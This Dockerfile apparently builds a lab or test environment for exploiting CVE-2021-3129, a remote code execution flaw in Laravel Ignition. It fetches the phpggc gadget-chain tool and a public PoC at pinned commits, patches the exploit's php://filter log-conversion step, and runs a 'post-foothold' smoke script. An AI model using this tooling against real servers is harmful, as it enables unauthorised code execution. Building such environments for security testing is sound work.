FROM python:3.12-slim-bookworm

ENV PYTHONDONTWRITEBYTECODE=1 PYTHONUNBUFFERED=1
WORKDIR /opt/cve

RUN apt-get update \
 && apt-get install -y --no-install-recommends openssh-client ca-certificates git php-cli \
 && rm -rf /var/lib/apt/lists/* \
 && python -m pip install --no-cache-dir requests==2.32.3

# Pin the public PHAR gadget-chain generator and the known CVE-2021-3129 PoC.
RUN git clone https://github.com/ambionics/phpggc.git /opt/cve/phpggc \
 && git -C /opt/cve/phpggc checkout f8aebde3a1abb88b02042fd12a71b4c61d6cfe2c \
 && git clone https://github.com/nth347/CVE-2021-3129_exploit.git /tmp/cve-2021-3129 \
 && git -C /tmp/cve-2021-3129 checkout 806f54b206b0c583eb3c0707a2149e4f648ff61c \
 && cp /tmp/cve-2021-3129/exploit.py /opt/cve/exploit.py \
 && python -c "from pathlib import Path; p=Path('/opt/cve/exploit.py'); s=p.read_text(); old='if (send(url,\\n             \\\"php://filter/read=convert.quoted-printable-decode|convert.iconv.utf-16le.utf-8|convert.base64\\\"\\n             \\\"-decode/resource=../storage/logs/laravel.log\\\").status_code == 200):'; new='convert_response = send(url,\\n             \\\"php://filter/read=convert.quoted-printable-decode|convert.iconv.utf-16le.utf-8|convert.base64\\\"\\n             \\\"-decode/resource=../storage/logs/laravel.log\\\");\\n    if convert_response.status_code == 200:'; assert old in s; s=s.replace(old,new); s=s.replace('response.status_code, response.text[:1200]', 'convert_response.status_code, convert_response.text[:1200]'); p.write_text(s)" \\
 && rm -rf /tmp/cve-2021-3129 \
 && php -r 'if (!in_array("phar", stream_get_wrappers(), true)) { exit(1); }'

COPY post_foothold_smoke.py /opt/post_foothold_smoke.py
COPY full_chain_e2e.py /opt/full_chain_e2e.py

ENTRYPOINT ["python"]
CMD ["/opt/post_foothold_smoke.py"]
